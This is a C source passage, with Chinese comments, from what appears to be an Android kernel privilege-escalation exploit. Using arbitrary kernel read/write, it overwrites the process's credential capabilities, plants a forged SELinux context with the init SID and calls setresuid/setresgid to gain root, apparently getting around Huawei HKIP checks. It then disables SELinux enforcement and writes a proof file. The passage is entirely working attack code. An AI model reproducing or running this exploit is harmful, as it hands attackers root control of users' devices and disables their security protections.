        /* ---------- 阶段 6 v5：把 cred->security 换成 payload 里的假 tsec（SID=init 1570），
         * 然后 setresgid/setresuid（合法 commit_creds → HKIP hvc 注册） → uid 0 ---------- */
        int uid0 = 0;
        {
          pin_to_core(0);
          uint64_t off0 = 0;
          noh_kread(hfd, (uintptr_t)(g_text + OFF_PER_CPU_OFFSET), &off0, 8);
          uint64_t eta = g_text + OFF_ENTRY_TASK + off0;
          uint64_t taskp = 0, taskp2 = 0;
          ssize_t o2 = noh_kread(hfd, (uintptr_t)eta, &taskp, 8);
          ssize_t o3 = noh_kread(hfd, (uintptr_t)eta, &taskp2, 8);
          int mypid = (int)getpid();
          LOG("[*] stage6: task=%016llx/%016llx pid=%d (o2=%zd o3=%zd)",
              (unsigned long long)taskp, (unsigned long long)taskp2, mypid, o2, o3);
          if (!(o2 == 8 && taskp == taskp2 && taskp >= 0xffffffc000000000ULL && mypid > 0 && mypid < 0x8000)) return 27;
          uint64_t credp = 0, secp = 0;
          if (noh_kread(hfd, (uintptr_t)(taskp + OFF_TASK_CRED), &credp, 8) != 8 || credp < 0xffffffc000000000ULL) return 28;
          noh_kread(hfd, (uintptr_t)(credp + 0x78), &secp, 8);
          uint64_t cf[24];
          memset(cf, 0, sizeof(cf));
          noh_kread(hfd, (uintptr_t)credp, cf, 192);
          LOG("[*] stage6: cred=%016llx sec=%016llx uid=%u eff=%016llx perm=%016llx bset=%016llx",
              (unsigned long long)credp, (unsigned long long)secp,
              (unsigned)((cf[0] >> 32) & 0xffffffffULL), (unsigned long long)cf[7],
              (unsigned long long)cf[6], (unsigned long long)cf[8]);
          /* 1) 补 E/B（保持 P/I=0） */
          uint64_t full_caps = 0x7fffffffffULL;
          if (noh_kwrite(hfd, (uintptr_t)(credp + 0x38), &full_caps, 8) != 8) return 29;
          if (noh_kwrite(hfd, (uintptr_t)(credp + 0x40), &full_caps, 8) != 8) return 30;
          /* 2) 造假 tsec：sid/ osid = 1570 (init) */
          uintptr_t fake_tsec = payload_base + 0x5000;
          uint32_t tsec[6];
          memset(tsec, 0, sizeof(tsec));
          tsec[0] = 1570; tsec[1] = 1570;
          if (noh_kwrite(hfd, fake_tsec, tsec, sizeof(tsec)) != (ssize_t)sizeof(tsec)) return 31;
          if (noh_kwrite(hfd, (uintptr_t)(credp + 0x78), &fake_tsec, 8) != 8) return 32;
          LOG("[*] stage6: switched cred->security to fake tsec @%016zx (sid=1570 init)", (size_t)fake_tsec);
          errno = 0;
          long rg = syscall(SYS_setresgid, 0, 0, 0);
          int eg = errno;
          LOG("[*] stage6: setresgid ret=%ld errno=%d -> gid=%u egid=%u", rg, eg, (unsigned)getgid(), (unsigned)getegid());
          if (rg != 0) {
            noh_kwrite(hfd, (uintptr_t)(credp + 0x78), &secp, 8);
            return 100 + (eg > 30 ? 30 : eg);
          }
          errno = 0;
          long ru = syscall(SYS_setresuid, 0, 0, 0);
          int eu = errno;
          LOG("[*] stage6: setresuid ret=%ld errno=%d -> uid=%u euid=%u", ru, eu, (unsigned)getuid(), (unsigned)geteuid());
          if (ru != 0) return 140 + (eu > 30 ? 30 : eu);
          {
            uint8_t ub = 0, gb = 0;
            noh_kread(hfd, (uintptr_t)(g_text + OFF_HKIP_UID_BITS + (unsigned)(mypid >> 3)), &ub, 1);
            noh_kread(hfd, (uintptr_t)(g_text + OFF_HKIP_GID_BITS + (unsigned)(mypid >> 3)), &gb, 1);
            LOG("[*] stage6: hkip bits uid=%02x gid=%02x (mask=%02x)",
                (unsigned)ub, (unsigned)gb, (unsigned)(1u << (mypid & 7)));
          }
          {
            uint64_t nc = 0;
            noh_kread(hfd, (uintptr_t)(taskp + OFF_TASK_CRED), &nc, 8);
            uint64_t nf[4];
            memset(nf, 0, sizeof(nf));
            if (nc >= 0xffffffc000000000ULL) noh_kread(hfd, (uintptr_t)nc, nf, 32);
            LOG("[*] stage6: new cred=%016llx uid=%u euid=%u gid=%u eff=%016llx",
                (unsigned long long)nc, (unsigned)((nf[0] >> 32) & 0xffffffffULL),
                (unsigned)(nf[2] & 0xffffffffULL), (unsigned)((nf[1] >> 32) & 0xffffffffULL),
                (unsigned long long)nf[3]);
          }
          if (getuid() == 0 && geteuid() == 0) {
            uid0 = 1;
            int efd = open("/sys/fs/selinux/enforce", O_WRONLY|O_CLOEXEC);
            ssize_t ew = -1; int e_we = 0;
            if (efd >= 0) { errno = 0; ew = write(efd, "0\n", 2); e_we = errno; close(efd); }
            LOG("[*] stage6: setenforce open=%d write=%zd(errno=%d)", efd, ew, e_we);
            int pf = open("/data/local/tmp/stage6_proof.txt", O_CREAT|O_WRONLY|O_TRUNC|O_CLOEXEC, 0644);
            if (pf >= 0) {
              const char *m = "uid0 stage6 v5\n";
              ssize_t w = write(pf, m, strlen(m)); (void)w;
              close(pf);
            }
            struct stat st;
            if (stat("/data/local/tmp/stage6_proof.txt", &st) == 0)
              LOG("[*] stage6: proof file uid=%u", (unsigned)st.st_uid);
            LOG("[+] stage6: UID=0 OK (sid init)");
            return 0;
          }
          return 175;
        }
